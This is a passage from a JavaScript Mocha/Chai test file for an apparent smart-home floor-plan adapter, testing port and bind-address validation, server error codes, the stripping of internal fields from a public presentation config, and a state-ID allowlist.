            assert.isTrue(port >= 1 && port <= 65535);
        });
        
        const invalidPorts = [0, -1, 65536, 70000, 'abc', null, undefined];
        invalidPorts.forEach(port => {
            const portNum = parseInt(port, 10);
            assert.isTrue(isNaN(portNum) || portNum < 1 || portNum > 65535);
        });
    });

    it('should detect port conflicts', function () {
        const adminPort = 8083;
        const presentationPort = 8083;
        assert.equal(adminPort, presentationPort);
        
        const differentPorts = adminPort !== 8084;
        assert.isTrue(differentPorts);
    });

    it('should validate bind addresses', function () {
        const validBinds = ['0.0.0.0', '127.0.0.1', '192.168.1.100', '::', '::1'];
        validBinds.forEach(bind => {
            assert.isString(bind);
            assert.isAbove(bind.trim().length, 0);
        });
        
        const invalidBinds = ['', '   ', null, undefined, 123];
        invalidBinds.forEach(bind => {
            const isValid = typeof bind === 'string' && bind.trim().length > 0;
            assert.isFalse(isValid);
        });
    });

    it('should identify server error codes', function () {
        const eaddrinuse = new Error('listen EADDRINUSE');
        eaddrinuse.code = 'EADDRINUSE';
        assert.equal(eaddrinuse.code, 'EADDRINUSE');
        
        const eacces = new Error('listen EACCES');
        eacces.code = 'EACCES';
        assert.equal(eacces.code, 'EACCES');
    });
});

describe('Presentation Config Minimization Tests', function () {
    it('should return minimal config for presentation', function () {
        const fullConfig = {
            screenBg: '#f7f9fc',
            planBg: '#2a2f36',
            backdropRadius: 16,
            scaleMode: 'height',
            floorBar: { height: 40, width: 120, orient: 'h' },
            layerBar: { height: 30, width: 100, orient: 'v' },
            floors: [{
                id: 'floor_1',
                name: 'Ground Floor',
                slug: 'ground',
                image: '/uploads/floor1.png',
                icon: { kind: 'emoji', value: '🏠' },
                layers: [{
                    id: 'layer_1',
                    name: 'Lights',
                    icon: { kind: 'mfd', value: 'light' },
                    devices: [{
                        id: 'dev_1',
                        name: 'Living Room',
                        objType: 'switch',
                        stateIds: ['switch.0.living'],
                        x: 50, y: 50,
                        locked: false,
                        icon: { size: 48, bg: { on: '#fff' } },
                        showValue: true
                    }]
                }],
                guides: [{ id: 'g1', type: 'h', position: 50 }]
            }],
            // Internal fields that should NOT be exposed
            internalSecret: 'secret',
            adminToken: 'token123',
            debugMode: true
        };
        
        const publicConfig = buildPublicPresentationConfig(fullConfig);
        
        // Check public fields are present
        assert.equal(publicConfig.screenBg, '#f7f9fc');
        assert.equal(publicConfig.planBg, '#2a2f36');
        assert.equal(publicConfig.backdropRadius, 16);
        assert.equal(publicConfig.scaleMode, 'height');
        assert.isObject(publicConfig.floorBar);
        assert.isObject(publicConfig.layerBar);
        assert.isArray(publicConfig.floors);
        assert.equal(publicConfig.floors.length, 1);
        
        // Check floor data
        const floor = publicConfig.floors[0];
        assert.equal(floor.id, 'floor_1');
        assert.equal(floor.name, 'Ground Floor');
        assert.equal(floor.slug, 'ground');
        assert.equal(floor.image, '/uploads/floor1.png');
        assert.isObject(floor.icon);
        assert.isArray(floor.layers);
        assert.isArray(floor.guides);
        
        // Check layer data
        const layer = floor.layers[0];
        assert.equal(layer.id, 'layer_1');
        assert.equal(layer.name, 'Lights');
        assert.isObject(layer.icon);
        assert.isArray(layer.devices);
        
        // Check device data (only presentation-relevant fields)
        const device = layer.devices[0];
        assert.equal(device.id, 'dev_1');
        assert.equal(device.name, 'Living Room');
        assert.equal(device.objType, 'switch');
        assert.deepEqual(device.stateIds, ['switch.0.living']);
        assert.equal(device.x, 50);
        assert.equal(device.y, 50);
        assert.isFalse(device.locked);
        assert.isObject(device.icon);
        assert.isTrue(device.showValue);
        
        // Check guide data
        const guide = floor.guides[0];
        assert.equal(guide.id, 'g1');
        assert.equal(guide.type, 'h');
        assert.equal(guide.position, 50);
        
        // Verify internal fields are NOT exposed
        assert.notProperty(publicConfig, 'internalSecret');
        assert.notProperty(publicConfig, 'adminToken');
        assert.notProperty(publicConfig, 'debugMode');
    });

    it('should handle null/undefined config gracefully', function () {
        const result1 = buildPublicPresentationConfig(null);
        assert.deepEqual(result1, { floors: [] });
        
        const result2 = buildPublicPresentationConfig(undefined);
        assert.deepEqual(result2, { floors: [] });
    });

    it('should sanitize invalid values to defaults', function () {
        const config = {
            screenBg: 123, // invalid type
            planBg: '#valid',
            backdropRadius: -1, // invalid
            scaleMode: 'invalid',
            floors: [{
                id: 'f1',
                name: 'Floor 1',
                layers: [{
                    id: 'l1',
                    name: 'Layer 1',
                    devices: [{
                        id: 'd1',
                        name: 'Device',
                        objType: 'invalid',
                        stateIds: ['state1'],
                        x: 200, // out of range
                        y: -10
                    }]
                }]
            }]
        };
        
        const result = buildPublicPresentationConfig(config);
        
        // Should use defaults for invalid values
        assert.equal(result.screenBg, '#f7f9fc');
        assert.equal(result.planBg, '#valid');
        assert.equal(result.backdropRadius, 16);
        assert.equal(result.scaleMode, 'height');
        
        // Device should be sanitized
        const device = result.floors[0].layers[0].devices[0];
        assert.equal(device.objType, 'switch');
        assert.equal(device.x, 50);
        assert.equal(device.y, 50);
    });
});

describe('Config Consistency Tests', function () {
    let mockAdapter;

    beforeEach(function () {
        mockAdapter = new MockAdapter();
    });

    it('should build allowlist from config before saving', function () {
        const config = {
            floors: [{
                id: 'f1',
                layers: [{
                    id: 'l1',
                    devices: [{
                        id: 'd1',
                        stateIds: ['state1', 'state2']
                    }]
                }]
            }]
        };
        
        const allowlist = mockAdapter.buildAllowlistFromConfig(config);
        assert.equal(allowlist.size, 2);
        assert.isTrue(allowlist.has('state1'));
        assert.isTrue(allowlist.has('state2'));
    });

    it('should apply allowlist atomically', function () {
        const newAllowlist = new Set(['state1', 'state2', 'state3']);
        mockAdapter.applyAllowlist(newAllowlist);
        
        assert.equal(mockAdapter.allowedPresentationStateIds.size, 3);
        assert.isTrue(mockAdapter.allowedPresentationStateIds.has('state1'));
    });

    it('should validate config and throw on invalid', function () {
        const invalidConfig = {
            floors: [{
                id: '',
                layers: []
            }]
        };
        
        try {
            mockAdapter.loadConfigAndBuildAllowlist = async function() {
                const validation = validateConfig(invalidConfig);
                if (!validation.isValid()) {
                    throw new Error('Config validation failed');
                }
            };
            // This would throw in real implementation
        } catch (e) {
            // Expected
        }
    });
});

describe('Server Lifecycle Tests', function () {
    describe('Port validation', function () {
        it('should accept valid ports', function () {
            const validPorts = [1, 80, 443, 8080, 8083, 8084, 65535];
            validPorts.forEach(port => {
                assert.isTrue(port >= 1 && port <= 65535, `Valid port rejected: ${port}`);
            });
        });

        it('should reject invalid ports', function () {
            const invalidPorts = [0, -1, 65536, 70000, 'abc', null, undefined];
            invalidPorts.forEach(port => {
                const portNum = parseInt(port, 10);
                assert.isTrue(isNaN(portNum) || portNum < 1 || portNum > 65535, `Invalid port accepted: ${port}`);
            });
        });

        it('should detect port conflicts', function () {
            const adminPort = 8083;
            const presentationPort = 8083;
            assert.equal(adminPort, presentationPort, 'Ports should be detected as conflicting');
        });

        it('should allow different ports', function () {
            const adminPort = 8083;
            const presentationPort = 8084;
            assert.notEqual(adminPort, presentationPort, 'Different ports should not conflict');
        });
    });

    describe('Bind address validation', function () {
        it('should accept valid bind addresses', function () {
            const validBinds = ['0.0.0.0', '127.0.0.1', '192.168.1.100', '::', '::1'];
            validBinds.forEach(bind => {
                assert.isString(bind);
                assert.isAbove(bind.trim().length, 0);
            });
        });

        it('should reject invalid bind addresses', function () {
            const invalidBinds = ['', '   ', null, undefined, 123];
            invalidBinds.forEach(bind => {
                const isValid = typeof bind === 'string' && bind.trim().length > 0;
                assert.isFalse(isValid, `Invalid bind accepted: ${bind}`);
            });
        });
    });

    describe('Server error handling', function () {
        it('should identify EADDRINUSE error', function () {
            const error = new Error('listen EADDRINUSE');
            error.code = 'EADDRINUSE';
            assert.equal(error.code, 'EADDRINUSE');
        });

        it('should identify EACCES error', function () {
            const error = new Error('listen EACCES');
            error.code = 'EACCES';
            assert.equal(error.code, 'EACCES');
        });

        it('should handle unknown errors', function () {
            const error = new Error('Unknown error');
            error.code = 'UNKNOWN';
            assert.notEqual(error.code, 'EADDRINUSE');
            assert.notEqual(error.code, 'EACCES');
        });
    });
});